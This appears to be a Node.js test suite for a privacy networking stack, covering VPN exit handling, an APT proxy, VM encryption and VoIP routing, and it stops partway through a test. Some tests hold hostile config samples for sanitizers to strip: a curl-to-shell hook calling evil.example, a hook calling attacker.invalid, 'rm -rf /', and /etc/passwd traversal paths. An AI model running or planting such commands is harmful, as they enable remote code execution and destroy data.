import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { createHash } from "node:crypto";
import fs from "node:fs";
import https from "node:https";
import net from "node:net";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import { ed25519, x25519 } from "@noble/curves/ed25519.js";
import { bytesToHex, randomBytes } from "@noble/hashes/utils.js";
import {
  assertSafeAptPath,
  deriveBridgeKemFromEdSecret,
  openBridgeRequest,
  resolveBridgeDins,
  sealBridgeResponse,
} from "../dins-bridge.mjs";
import { executeBridgeAction } from "../dins-bridge-tls.mjs";
import {
  PORT_SHARD_CAPACITY,
  PORT_SHARD_ROLLOVER_THRESHOLD,
  buildContainerPortMap,
  createDinsAptProxy,
  createDinsPortForwarder,
  generateIsolatedVmFirewall,
} from "../dins-subnet-bridge.mjs";
import { DISPOSITION_CODES, enforceVoipDisposition } from "../distributed.mjs";
import {
  API_KEY_VPN_PROVIDER_IDS,
  EXIT_VPN_PROVIDERS,
  createExitVpnManager,
  createExitVpnWatchdog,
  createPublicExitPool,
  createPublicExitRevocation,
  generateExitKillSwitchNft,
  parseVpnGateCsv,
  sanitizeOvpnConfig,
  sanitizeWireGuardConfig,
  signPublicExitLsa,
  verifyPublicExitLsa,
} from "../exit-vpn.mjs";
import { childOf } from "../contract.mjs";
import { createGuiServer, sealClientRpcEnvelope } from "../gui/gui-server.mjs";
import { nodeChildOf } from "../nodeid.mjs";
import { recover, stripe } from "../swarm.mjs";
import { boot } from "./support/harness.mjs";
import {
  buildVmProvisionPlan,
  deriveContainerVaultKey,
  deriveVmFdeKey,
  openContainerHead,
  renderGuestAptDinsConfig,
  sealContainerHead,
  verifyDebianSha512,
} from "../vm-manager.mjs";
import {
  createOneShotLuksKeySocket,
  parseGuestPortAgentLine,
  verifyBootArtifacts,
} from "../vm-runtime.mjs";
import {
  VODINS_COVER_FRAME_BYTES,
  VODINS_PROTOCOL,
  VODINS_WFQ_COVER_CLASS,
  acceptCallOffer,
  assertMandatoryGarlicRoute,
  buildVoipSwarmEnvelope,
  completeCallHandshake,
  createCallOffer,
  createCoverVoiceFrame,
  deriveVodinsRoute,
  openVoiceFrame,
  recoverVoipSwarmEnvelope,
  sealVoiceFrame,
} from "../voip-engine.mjs";

function makeActor(phone) {
  const edSk = randomBytes(32);
  const edPub = bytesToHex(ed25519.getPublicKey(edSk));
  const edSecret = bytesToHex(edSk);
  const x = x25519.keygen();
  const kem = deriveBridgeKemFromEdSecret(edSecret);
  return {
    edPub,
    edSecret,
    xPub: bytesToHex(x.publicKey),
    xSecret: bytesToHex(x.secretKey),
    kemPub: kem.kemPub,
    kemSecret: kem.kemSecret,
    phone,
  };
}

function makeSelfSignedCert() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "ft-apt-cert-"));
  const keyPath = path.join(dir, "key.pem");
  const certPath = path.join(dir, "cert.pem");
  execFileSync("openssl", [
    "req", "-x509", "-newkey", "ec", "-pkeyopt", "ec_paramgen_curve:prime256v1",
    "-keyout", keyPath, "-out", certPath, "-days", "1", "-nodes", "-subj", "/CN=127.0.0.1",
  ], { stdio: "ignore" });
  const key = fs.readFileSync(keyPath);
  const cert = fs.readFileSync(certPath);
  fs.rmSync(dir, { recursive: true, force: true });
  return { key, cert };
}

test("VoDINS (ft-vodins-pq-v1): DINS subnet/port binding, mandatory always-Garlic enforcement, 0xe9dc disposition & RS(4,2) loss recovery", () => {
  assert.equal(VODINS_PROTOCOL, "ft-vodins-pq-v1");
  assert.throws(() => assertMandatoryGarlicRoute({ garlicHop: false }), /mandatory zero-knowledge garlic/i);
  assert.throws(() => assertMandatoryGarlicRoute({ allowClearnet: true }), /mandatory zero-knowledge garlic/i);

  const policy = assertMandatoryGarlicRoute();
  assert.equal(policy.mandatoryGarlic, true);
  assert.equal(policy.dispositionCode, 0xe9dc);
  assert.equal(policy.zeroIpEndpoints, true);

  const disp = enforceVoipDisposition({ passive: true, active: false });
  assert.equal(disp.dispositions.active, true);
  assert.ok(disp.codes.includes(DISPOSITION_CODES.active));
  assert.ok(disp.weights[2] >= 4, "WFQ SERVICE class must have weight >= 4 under 0xe9dc");
  assert.ok(disp.weights[3] >= 2, "WFQ RELAY class must have weight >= 2 under 0xe9dc");

  const alice = makeActor("555-010-1001");
  const bob = makeActor("555-010-2002");
  const { offer, session: caller } = createCallOffer({ caller: alice, callee: bob });
  assert.equal(offer.proto, "ft-vodins-pq-v1");
  assert.equal(offer.garlicMandatory, true);
  assert.ok(offer.vodinsDinsHost.endsWith(".tomato"));

  const expectedRoute = deriveVodinsRoute(alice.edPub, bob.edPub, offer.callId);
  assert.equal(offer.vodinsSubnet, expectedRoute.vodinsSubnet);
  assert.equal(offer.vodinsPort, expectedRoute.vodinsPort);

  // Tampered VoDINS subnet or stripped garlicMandatory must be rejected
  assert.throws(() => acceptCallOffer({ ...offer, garlicMandatory: false }, bob), /mandatory garlic/i);
  assert.throws(() => acceptCallOffer({ ...offer, vodinsPort: offer.vodinsPort + 1 }, bob), /subnet binding mismatch/i);

  const { answer, session: callee } = acceptCallOffer(offer, bob);
  assert.equal(answer.proto, "ft-vodins-pq-v1");
  completeCallHandshake(caller, answer);

  const frame = sealVoiceFrame(caller, new Uint8Array([1, 2, 3, 4, 5, 6, 7, 8]));
  assert.equal(frame.proto, "ft-vodins-pq-v1");
  assert.equal(frame.vodinsPort, offer.vodinsPort);
  const opened = openVoiceFrame(callee, frame);
  assert.deepEqual([...opened.audio], [1, 2, 3, 4, 5, 6, 7, 8]);

  // RS(4,2) Data Swarm parity recovery survives 2 lost cloves per stripe
  const wire = new TextEncoder().encode(JSON.stringify(frame));
  const env = buildVoipSwarmEnvelope(wire, stripe);
  assert.equal(env.swarmParity, true);
  assert.equal(env.cells.length, 6);
  const survived = env.cells.slice(2); // drop 2 of 6 shards
  const rebuilt = recoverVoipSwarmEnvelope(survived, recover);
  assert.deepEqual(rebuilt, wire);
});

test("Fail-Closed Exit VPN: blocks clearnet without VPN, sanitizes OpenVPN/WireGuard RCE hooks, gates VPN Gate 3-month log ack & emits kill-switch", async () => {
  // Fail-closed check: clearnet RPC & APT MUST refuse when exitVpnActive=false
  await assert.rejects(
    () => executeBridgeAction({ action: "rpc", chain: "eth", method: "eth_blockNumber", params: [] }, { requireExitVpn: true, exitVpnActive: false }),
    /FAIL-CLOSED/i,
  );
  await assert.rejects(
    () => executeBridgeAction({ action: "apt.fetch", path: "/debian/dists/bookworm/InRelease" }, { requireExitVpn: true, exitVpnActive: false }),
    /FAIL-CLOSED/i,
  );

  // OpenVPN anti-RCE sanitizer
  const maliciousOvpn = [
    "client",
    "dev tun",
    "proto tcp",
    "remote 203.0.113.42 443",
    "script-security 3",
    "up /bin/sh -c 'curl evil.example | sh'",
    "down /tmp/pwn.sh",
    "plugin /tmp/evil.so",
    "management 0.0.0.0 7505",
    "cipher AES-256-GCM",
    "<ca>\n-----BEGIN CERTIFICATE-----\nMIIB\n-----END CERTIFICATE-----\n</ca>",
  ].join("\n");
  const cleanOvpn = sanitizeOvpnConfig(maliciousOvpn);
  assert.ok(cleanOvpn.sanitized.includes("script-security 0"));
  assert.ok(cleanOvpn.sanitized.includes("route-nopull"));
  assert.ok(!cleanOvpn.sanitized.includes("/bin/sh"));
  assert.ok(!cleanOvpn.sanitized.includes("plugin"));
  assert.ok(cleanOvpn.strippedDirectives.includes("up"));
  assert.ok(cleanOvpn.strippedDirectives.includes("plugin"));

  // Reject private SSRF OpenVPN remote
  assert.throws(() => sanitizeOvpnConfig("client\nremote 127.0.0.1 1194\n"), /private\/loopback/i);

  // WireGuard anti-hook sanitizer
  const maliciousWg = [
    "[Interface]",
    "PrivateKey = AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=",
    "Address = 10.64.0.2/32",
    "PostUp = iptables -t nat -A POSTROUTING; curl attacker.invalid",
    "PreDown = rm -rf /",
    "[Peer]",
    "PublicKey = BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB=",
    "Endpoint = 198.51.100.10:51820",
    "AllowedIPs = 0.0.0.0/0",
  ].join("\n");
  const cleanWg = sanitizeWireGuardConfig(maliciousWg);
  assert.ok(!cleanWg.sanitized.includes("PostUp"));
  assert.ok(!cleanWg.sanitized.includes("PreDown"));
  assert.ok(cleanWg.strippedDirectives.includes("PostUp"));
  assert.throws(
    () => sanitizeWireGuardConfig("[Interface]\nPrivateKey = AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=\n[Peer]\nPublicKey = BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB=\nEndpoint = 10.0.0.1:51820\n"),
    /private\/loopback/i,
  );

  // VPN Gate CSV parser + mandatory Tsukuba log acknowledgement
  const fakeOvpnB64 = Buffer.from(maliciousOvpn, "utf8").toString("base64");
  const csv = [
    "*vpn_servers",
    "#HostName,IP,Score,Ping,Speed,CountryLong,CountryShort,NumVpnSessions,Uptime,TotalUsers,TotalTraffic,LogType,Operator,Message,OpenVPN_ConfigData_Base64",
    `vpn-jp-1,203.0.113.42,950000,18,500000000,Japan,JP,42,86400000,1000,99999,2weeks,University of Tsukuba,,${fakeOvpnB64}`,
    `vpn-ssrf,127.0.0.1,999999,1,999999999,Local,LO,1,1000,1,1,2weeks,Evil,,${fakeOvpnB64}`,
  ].join("\n");
  const parsed = parseVpnGateCsv(csv);
  assert.equal(parsed.length, 1);
  assert.equal(parsed[0].ip, "203.0.113.42");
  assert.ok(!parsed[0].sanitizedOvpn.includes("/bin/sh"));

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "ft-evpn-"));
  try {
    const mgr = createExitVpnManager({ dataDir: tmpDir });
    assert.equal(mgr.status().clearnetTunnelAllowed, false);
    assert.throws(() => mgr.assertExitReady("test"), /FAIL-CLOSED/);
    assert.throws(() => mgr.configure({ provider: "vpngate-tsukuba", configText: maliciousOvpn, acknowledgeTsukubaLogs: false }), /acknowledgeTsukubaLogs=true/);
    const active = mgr.configure({ provider: "vpngate-tsukuba", configText: maliciousOvpn, acknowledgeTsukubaLogs: true });
    assert.equal(active.clearnetTunnelAllowed, true);
    const ks = mgr.killSwitchRules();
    assert.equal(ks.armed, true);
    assert.ok(ks.nft.includes("policy drop"));
    assert.ok(ks.nft.includes("ip daddr 10.250.0.0/16 oifname \"tun-ft-exit\" drop"));
    assert.ok(generateExitKillSwitchNft({ vpnServerIp: "203.0.113.42", vpnServerPort: 443, vpnProto: "tcp" }).includes("203.0.113.42"));
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test("DINS Cryptographic Subnets & Live apt.debian.bridge.tomato PQ Tunnel Proxy (same X25519+ML-KEM-768 protocol as crypto)", async () => {
  assert.equal(resolveBridgeDins("apt.debian.bridge.tomato")?.id, "debian");
  assert.equal(resolveBridgeDins("apt.ubuntu.bridge.tomato")?.id, "ubuntu");
  assert.equal(assertSafeAptPath("/debian/dists/bookworm/InRelease"), "/debian/dists/bookworm/InRelease");
  assert.equal(assertSafeAptPath("/ubuntu/dists/noble/InRelease"), "/ubuntu/dists/noble/InRelease");
  assert.throws(() => assertSafeAptPath("/debian/../../etc/passwd"), /unsafe APT/i);
  assert.throws(() => assertSafeAptPath("/ubuntu/dists/noble/InRelease", { distro: "debian" }), /official \/debian\//i);
  assert.throws(() => assertSafeAptPath("/arch/extra/os/x86_64/extra.db"), /official \/debian\//i);

  const actor = makeActor("555-019-1234");
  const portMap = buildContainerPortMap({
    rootSeed: Buffer.from(actor.edSecret, "hex"),
    networkId: "mainnet",
    nodePub: actor.edPub,
    vmLabel: "debian-blog",
    handle: "alice",
    guestPorts: [
      { svc: "blog-http", guestPort: 80 },
      { svc: "blog-https", guestPort: 443 },
      { svc: "ssh", guestPort: 22 },
    ],
  });
  assert.equal(portMap.zeroHostPortsExposed, true);
  assert.equal(portMap.garlicMandatory, true);
  assert.equal(portMap.mappings.length, 3);
  assert.equal(portMap.mappings[0].dinsFqdn, "blog-http.debian-blog.alice.tomato");
  assert.ok(portMap.mappings[0].i2pDest.endsWith(".b32.i2p"));
  assert.ok(generateIsolatedVmFirewall({ vmIp: portMap.guestIp }).includes("table inet ft_vm_isolation"));

  // Start mock TLS 1.3 Debian APT mirror + live DINS-APT PQ translating proxy
  const { key, cert } = makeSelfSignedCert();
  const sampleInRelease = "Origin: Debian\nSuite: stable\nCodename: bookworm\nSHA256:\n deadbeef 123 main/binary-amd64/Packages.xz\n";
  const mockMirror = https.createServer({ key, cert, minVersion: "TLSv1.3" }, (req, res) => {
    if (req.url === "/debian/dists/bookworm/InRelease") {
      res.writeHead(200, { "content-type": "text/plain" });
      res.end(sampleInRelease);
    } else {
      res.writeHead(404);
      res.end("Not found");
    }
  });
  await new Promise((resolve) => mockMirror.listen(0, "127.0.0.1", resolve));
  const mirrorPort = mockMirror.address().port;

  const bridgeNode = makeActor("555-019-9999");
  const aptProxy = createDinsAptProxy({
    host: "127.0.0.1",
    port: 0,
    clientEdPub: actor.edPub,
    getBridgePeer: async () => ({
      edPub: bridgeNode.edPub,
      xPub: bridgeNode.xPub,
      kemPub: bridgeNode.kemPub,
    }),
    sendBridgeEnvelope: async (env) => {
      const opened = openBridgeRequest(env, {
        bridgeEdPub: bridgeNode.edPub,
        bridgeXSecret: bridgeNode.xSecret,
        bridgeKemSecret: bridgeNode.kemSecret,
      });
      const result = await executeBridgeAction(opened.payload, {
        requireExitVpn: true,
        exitVpnActive: true,
        allowLoopbackTest: true,
        rejectUnauthorized: false,
        relayOverrides: { debian: [`https://127.0.0.1:${mirrorPort}`] },
      });
      return sealBridgeResponse({
        resKey: opened.resKey,
        reqId: opened.reqId,
        dins: opened.dins,
        chain: opened.chain,
        bridgeEdSecret: bridgeNode.edSecret,
        bridgeEdPub: bridgeNode.edPub,
        result,
        tlsInfo: result.tls,
      });
    },
  });

  try {
    const addr = await aptProxy.start();
    const okRes = await fetch(`http://127.0.0.1:${addr.port}/debian/dists/bookworm/InRelease`);
    assert.equal(okRes.status, 200);
    assert.equal(okRes.headers.get("x-ft-dins-route"), "apt.debian.bridge.tomato");
    const body = await okRes.text();
    assert.equal(body, sampleInRelease);
    assert.equal(okRes.headers.get("x-ft-sha256"), createHash("sha256").update(sampleInRelease).digest("hex"));

    // Path traversal & non-Debian upstream blocked with 403
    const badRes = await fetch(`http://127.0.0.1:${addr.port}/etc/passwd`);
    assert.equal(badRes.status, 403);
  } finally {
    await aptProxy.stop();
    await new Promise((resolve) => mockMirror.close(resolve));
  }
});

test("LUKS2 Debian VM Orchestrator, Workspace 15 Encrypted GUI IPC & --with-vm --headless Installer", async () => {
  const seed = bytesToHex(randomBytes(32));
  const fde1 = deriveVmFdeKey(seed, "debian-blog");
  const fde2 = deriveVmFdeKey(seed, "debian-blog");
  assert.equal(fde1.keyBytes.length, 64);
  assert.equal(fde1.fingerprint, fde2.fingerprint);
  fde1.zeroize();
  assert.ok(fde1.keyBytes.every((b) => b === 0));
  fde2.zeroize();

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "ft-vm-gui-"));
  const fakeImg = path.join(tmpDir, "debian-12-nocloud-amd64.qcow2");
  fs.writeFileSync(fakeImg, "mock-debian-qcow2-image-bytes");
  const realSha = createHash("sha512").update(fs.readFileSync(fakeImg)).digest("hex");
  const verified = verifyDebianSha512(fakeImg, `${realSha}  debian-12-nocloud-amd64.qcow2\n`, "debian-12-nocloud-amd64.qcow2");
  assert.equal(verified.verified, true);
  assert.throws(() => verifyDebianSha512(fakeImg, `${"0".repeat(128)}  debian-12-nocloud-amd64.qcow2\n`, "debian-12-nocloud-amd64.qcow2"), /SHA-512 mismatch/);

  const guestCfg = renderGuestAptDinsConfig("bookworm");
  assert.ok(guestCfg.aptConf.includes("10.250.0.1:3128"));
  assert.ok(guestCfg.resolvConf.includes("10.250.0.53"));

  const plan = buildVmProvisionPlan({ dataDir: tmpDir, rootSeedHex: seed, vmLabel: "debian-blog", release: "bookworm" });
  assert.equal(plan.networking.hostNicExposed, false);
  assert.equal(plan.networking.aptRelayDins, "apt.debian.bridge.tomato");
  assert.equal(plan.fde.format, "luks2");

  // Encrypted GUI IPC test for Workspace 15 + mandatory VoDINS refusal
  const gui = createGuiServer({ port: 0, nodeUrl: "http://127.0.0.1:1", dataDir: tmpDir });
  const started = await gui.start();
  let seq = 1;
  async function rpc(action, params = {}) {
    const { envelope, openResponse } = sealClientRpcEnvelope({
      serverXPubHex: started.serverXPub,
      seq: seq++,
      action,
      params,
    });
    const res = await fetch(`http://127.0.0.1:${started.port}/api/rpc`, {
      method: "POST",
      headers: { "content-type": "application/json", "x-ft-session": started.sessionToken },
      body: JSON.stringify(envelope),
    });
    const raw = await res.json();
    return openResponse(raw);
  }

  try {
    const created = await rpc("vault.create", { passphrase: "test-passphrase-strong", handle: "vmhost" });
    assert.equal(created.status, 200);

    // VoDINS refuses garlicHop: false over IPC
    const refusedDial = await rpc("voip.dial", { phone: "5551234567", garlicHop: false });
    assert.equal(refusedDial.status, 400);
    assert.match(refusedDial.data.error, /mandatory zero-knowledge garlic/i);

    // Provision LUKS2 VM & rebuild DINS subnets
    const prov = await rpc("vm.provision", { vmLabel: "myblog", release: "bookworm" });
    assert.equal(prov.status, 200);
    assert.equal(prov.data.vm.fde.format, "luks2");
    assert.equal(prov.data.ports.zeroHostPortsExposed, true);
    assert.equal(prov.data.ports.mappings.length, 3);

    // Exit VPN starts fail-closed
    const evpn0 = await rpc("exitvpn.status");
    assert.equal(evpn0.data.clearnetTunnelAllowed, false);

    // Configure sanitized custom OpenVPN -> active
    const evpn1 = await rpc("exitvpn.configure", {
      provider: "custom-openvpn",
      configText: "client\ndev tun\nproto udp\nremote 198.51.100.77 1194\nscript-security 2\nup /bin/sh\n",
    });
    assert.equal(evpn1.status, 200);
    assert.equal(evpn1.data.clearnetTunnelAllowed, true);
    assert.ok(evpn1.data.strippedDirectives.includes("up"));

    // Disable -> fail-closed again
    const evpn2 = await rpc("exitvpn.disable");
    assert.equal(evpn2.data.clearnetTunnelAllowed, false);

    // Installer --with-vm / -WithVM dry-run check (OS-aware across Linux, macOS, Windows)
    if (fs.existsSync(path.resolve("install.sh"))) {
      const envOut = path.join(tmpDir, "vm-headless.env");
      const out = execFileSync("sh", [
        path.resolve("install.sh"),
        "--network", "live",
        "--exit", "none",
        "--headless",
        "--with-vm",
        "--debian-release", "bookworm",
        "--env-file", envOut,
        "--dry-run",
      ], { encoding: "utf8" });
      assert.match(out, /TOMATO_GUI=0/);
      assert.match(out, /with-vm/);
      const envTxt = fs.readFileSync(envOut, "utf8");
      assert.match(envTxt, /TOMATO_VM_ENABLED=1/);
      assert.match(envTxt, /TOMATO_GUI=0/);
      assert.match(envTxt, /TOMATO_EXIT_VPN_FAIL_CLOSED=1/);
    } else if (fs.existsSync(path.resolve("install-mac.sh"))) {
      const plistDir = path.join(tmpDir, "plists");
      const out = execFileSync("sh", [
        path.resolve("install-mac.sh"),
        "--mode", "server",
        "--headless",
        "--with-vm",
        "--debian-release", "bookworm",
        "--network", "live",
        "--exit", "none",
        "--plist-dir", plistDir,
        "--data-dir", tmpDir,
        "--dry-run",
      ], { encoding: "utf8" });
      assert.match(out, /with-vm/);
      assert.match(out, /with_vm=1/);
    } else if (fs.existsSync(path.resolve("install-win.ps1"))) {
      const psTxt = fs.readFileSync(path.resolve("install-win.ps1"), "utf8");
      assert.match(psTxt, /\[switch\]\$WithVM/);
      assert.match(psTxt, /HypervisorPlatform/);
      assert.match(psTxt, /SoftwareFreedomConservancy\.QEMU/);
    }
  } finally {
    await gui.stop();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test("Sprint A: 2-level sub-nested key tree, encrypted Container Head (head.ftc) recall, and 65,535-port auto-sharding", () => {
  const owner = makeActor("555-020-0001");
  const node = makeActor("555-020-0002");
  const wrongOwner = makeActor("555-020-9999");
  const ownerChild = childOf(owner.edPub);
  const nodeChild = nodeChildOf(node.edPub);

  const vaultA = deriveContainerVaultKey(owner.edSecret, ownerChild);
  const vaultB = deriveContainerVaultKey(owner.edSecret, ownerChild);
  assert.equal(vaultA.keyBytes.length, 32);
  assert.deepEqual(vaultA.keyBytes, vaultB.keyBytes);
  vaultA.zeroize();
  vaultB.zeroize();

  const k1 = deriveVmFdeKey({
    rootSeedHex: owner.edSecret,
    edPubHex: owner.edPub,
    childHash: ownerChild,
    nodeChildHash: nodeChild,
    vmLabel: "blog-vm",
    diskUuid: "11111111-2222-4333-8444-555555555555",
  });
  const k2 = deriveVmFdeKey({
    rootSeedHex: owner.edSecret,
    edPubHex: owner.edPub,
    childHash: ownerChild,
    nodeChildHash: nodeChild,
    vmLabel: "blog-vm",
    diskUuid: "99999999-2222-4333-8444-555555555555",
  });
  assert.notEqual(k1.fingerprint, k2.fingerprint, "Different diskUuid must derive distinct LUKS2 key");
  assert.equal(k1.hierarchy, "24word-seed -> K_vault(childHash,genesis) -> K_luks(childHash,nodeChild,vmLabel,diskUuid)");
  k1.zeroize();
  k2.zeroize();

  // 65,535-port ceiling constants + forced auto-sharding across 3 shards (shardRolloverAt=3 with 7 ports)
  assert.equal(PORT_SHARD_CAPACITY, 64512);
  assert.equal(PORT_SHARD_ROLLOVER_THRESHOLD, 48384);
  const sharded = buildContainerPortMap({
    rootSeed: Buffer.from(owner.edSecret, "hex"),
    networkId: "mainnet",
    nodePub: node.edPub,
    vmLabel: "mega-blog",
    handle: "owner",
    shardRolloverAt: 3,
    guestPorts: [
      { svc: "p1", guestPort: 8001 },
      { svc: "p2", guestPort: 8002 },
      { svc: "p3", guestPort: 8003 },
      { svc: "p4", guestPort: 8004 },
      { svc: "p5", guestPort: 8005 },
      { svc: "p6", guestPort: 8006 },
      { svc: "p7", guestPort: 8007 },
    ],
  });
  assert.equal(sharded.portScaling.autoSharded, true);
  assert.equal(sharded.portScaling.shardsActive, 3);
  assert.equal(sharded.shards.length, 3);
  assert.equal(new Set(sharded.shards.map((s) => s.subnetHex)).size, 3);
  assert.equal(new Set(sharded.shards.map((s) => s.guestIp)).size, 3);
  assert.equal(sharded.mappings[3].shardIndex, 1);
  assert.equal(sharded.mappings[6].shardIndex, 2);

  // Encrypted Container Head (`head.ftc`) seal, recall & wrong-seed refusal
  const headEnv = sealContainerHead(
    {
      vmLabel: "mega-blog",
      diskUuid: "11111111-2222-4333-8444-555555555555",
      shardCount: sharded.portScaling.shardsActive,
      shards: sharded.shards,
      exitPolicy: { mode: "private", allowPublicFallback: true },
    },
    {
      rootSeedHex: owner.edSecret,
      edSecretHex: owner.edSecret,
      edPubHex: owner.edPub,
      childHash: ownerChild,
    },
  );
  const recalled = openContainerHead(headEnv, {
    rootSeedHex: owner.edSecret,
    expectedEdPub: owner.edPub,
  });
  assert.equal(recalled.vmLabel, "mega-blog");
  assert.equal(recalled.shardCount, 3);
  assert.equal(recalled.exitPolicy.allowPublicFallback, true);
  assert.throws(
    () => openContainerHead(headEnv, { rootSeedHex: wrongOwner.edSecret, expectedEdPub: wrongOwner.edPub }),
    /mismatch|decrypt|signature|signer/i,
  );
});

test("Sprint B: 15 verified API+key VPNs, 17 local zero-leak SVG favicons, Public Exit LSA Pool, 2s Watchdog, Private->Public Failover & server.mjs /v1/exit/* sync", async () => {
  // 15 API+key VPN providers + Custom WG/OVPN + Tsukuba VPN Gate
  assert.equal(API_KEY_VPN_PROVIDER_IDS.length, 15);
  for (const id of API_KEY_VPN_PROVIDER_IDS) {
    const p = EXIT_VPN_PROVIDERS[id];
    assert.ok(p, `Missing provider ${id}`);
    assert.equal(p.apiIntegrated, true);
    assert.equal(p.keyEnabling, true);
    assert.ok(p.icon.startsWith("/icons/vpn/"), `Provider ${id} must use local zero-leak SVG icon`);
    const svgFile = path.resolve("gui", p.icon.replace(/^\//, ""));
    assert.ok(fs.existsSync(svgFile), `Missing local SVG icon file ${svgFile}`);
  }
  const indexHtml = fs.readFileSync(path.resolve("gui/index.html"), "utf8");
  assert.ok(!/https?:\/\/[^"']*favicon/i.test(indexHtml), "Zero clearnet favicon URLs permitted in gui/index.html");

  // Signed Public Exit LSA + Pool + Instant Revocation
  const relayNode = makeActor("555-021-0001");
  const validB32 = `${"a".repeat(52)}.b32.i2p`;
  const pool = createPublicExitPool();
  const lsa = signPublicExitLsa({
    nodeEdPub: relayNode.edPub,
    nodeEdSecret: relayNode.edSecret,
    exitB32: validB32,
    bridgeXPub: relayNode.xPub,
    bridgeKemPub: relayNode.kemPub,
    providerId: "mullvad",
    bandwidthKbps: 250_000,
    ttlMs: 60_000,
  });
  assert.equal(verifyPublicExitLsa(lsa), true);
  assert.equal(pool.ingest(lsa).accepted, true);
  assert.equal(pool.list().length, 1);
  const rev = createPublicExitRevocation({
    nodeEdPub: relayNode.edPub,
    nodeEdSecret: relayNode.edSecret,
    exitB32: validB32,
    bridgeXPub: relayNode.xPub,
    bridgeKemPub: relayNode.kemPub,
    providerId: "mullvad",
    ts: lsa.ts + 10,
  });
  assert.equal(pool.ingest(rev).revoked, true);
  assert.equal(pool.list().length, 0);

  // 2s Watchdog drop detection (deterministic tick + timer lifecycle)
  let healthy = true;
  let downEvents = 0;
  let upEvents = 0;
  const wd = createExitVpnWatchdog({
    intervalMs: 250,
    probeFn: async () => healthy,
    onDown: () => { downEvents += 1; },
    onUp: () => { upEvents += 1; },
  });
  assert.equal(await wd.tick(), true);
  healthy = false;
  assert.equal(await wd.tick(), false);
  assert.equal(downEvents, 1, "Watchdog must fire onDown when VPN probe drops");
  healthy = true;
  assert.equal(await wd.tick(), true);
  assert.equal(upEvents, 1, "Watchdog must fire onUp when VPN probe recovers");

  // Live server.mjs /v1/admin/exit-vpn + /v1/exit/pool + /v1/exit/announce sync (IE-2)
  const { server, call, dir } = await boot();
  const adminToken = server.adminToken();
  const nodeB32 = `${"b".repeat(52)}.b32.i2p`;
  fs.writeFileSync(path.join(dir, "destination.txt"), nodeB32);
  try {
    const p0 = await call("GET", "/v1/exit/pool");
    assert.equal(p0.ok, true);
    assert.equal(p0.value.count, 0);

    // Announce external signed Public Exit LSA
    const annRes = await call("POST", "/v1/exit/announce", lsa);
    assert.equal(annRes.ok, true);
    const p1 = await call("GET", "/v1/exit/pool");
    assert.equal(p1.value.count, 1);

    // Push live Exit VPN state from GUI -> server.mjs via owner token (/v1/admin/exit-vpn)
    const adminSync = await call("POST", "/v1/admin/exit-vpn", {
      token: adminToken,
      provider: "mullvad",
      exitMode: "public",
      allowPublicFallback: true,
      publicExitLegalAck: true,
      configText: "[Interface]\nPrivateKey = AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=\n[Peer]\nPublicKey = BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB=\nEndpoint = 198.51.100.44:51820\n",
    });
    assert.equal(adminSync.ok, true, `adminSync failed: ${adminSync.error || ""}`);
    assert.equal(adminSync.value.exitMode, "public");
    assert.equal(adminSync.value.publicExitBroadcasting, true);
    const p2 = await call("GET", "/v1/exit/pool");
    assert.equal(p2.value.count, 2, "Enabling Public Exit Mode via /v1/admin/exit-vpn must auto-publish node's signed LSA");

    // Private-down -> Public Exit Pool failover inside createDinsAptProxy
    const { key, cert } = makeSelfSignedCert();
    const mirror = https.createServer({ key, cert, minVersion: "TLSv1.3" }, (req, res) => {
      res.writeHead(200, { "content-type": "text/plain" });
      res.end("Origin: Debian-Public-Pool-Failover\n");
    });
    await new Promise((r) => mirror.listen(0, "127.0.0.1", r));
    const mirrorPort = mirror.address().port;
    const pubExitActor = makeActor("555-021-8888");
    const failoverProxy = createDinsAptProxy({
      host: "127.0.0.1",
      port: 0,
      getBridgePeer: async () => { throw new Error("Local private Exit VPN is DOWN"); },
      sendBridgeEnvelope: async () => { throw new Error("Local private Exit VPN is DOWN"); },
      getPublicFallbackPeer: async () => ({
        edPub: pubExitActor.edPub,
        xPub: pubExitActor.xPub,
        kemPub: pubExitActor.kemPub,
        i2pDest: `${"c".repeat(52)}.b32.i2p`,
      }),
      sendPublicFallbackEnvelope: async (env) => {
        const opened = openBridgeRequest(env, {
          bridgeEdPub: pubExitActor.edPub,
          bridgeXSecret: pubExitActor.xSecret,
          bridgeKemSecret: pubExitActor.kemSecret,
        });
        const result = await executeBridgeAction(opened.payload, {
          requireExitVpn: true,
          exitVpnActive: true,
          allowLoopbackTest: true,
          rejectUnauthorized: false,
          relayOverrides: { debian: [`https://127.0.0.1:${mirrorPort}`] },
        });
        return sealBridgeResponse({
          resKey: opened.resKey,
          reqId: opened.reqId,
          dins: opened.dins,
          chain: opened.chain,
          bridgeEdSecret: pubExitActor.edSecret,
          bridgeEdPub: pubExitActor.edPub,
          result,
        });
      },
    });
    try {
      const fAddr = await failoverProxy.start();
      const res = await fetch(`http://127.0.0.1:${fAddr.port}/debian/dists/bookworm/InRelease`);
      assert.equal(res.status, 200);
      assert.equal(res.headers.get("x-ft-exit-via"), "public-exit-pool-failover");
      assert.match(await res.text(), /Debian-Public-Pool-Failover/);
    } finally {
      await failoverProxy.stop();
      await new Promise((r) => mirror.close(r));
    }
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test("Sprint C: vm-runtime evil-maid SHA-512 verification, one-shot RAM-only LUKS2 virtio-serial socket, live TCP port forwarder & local SVG serving", async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "ft-vmrt-"));
  try {
    // Evil-maid SHA-512 verification
    const kFile = path.join(tmpDir, "vmlinuz");
    const iFile = path.join(tmpDir, "initrd.img");
    fs.writeFileSync(kFile, "kernel-bytes-v1");
    fs.writeFileSync(iFile, "initrd-bytes-v1");
    const artifacts = [
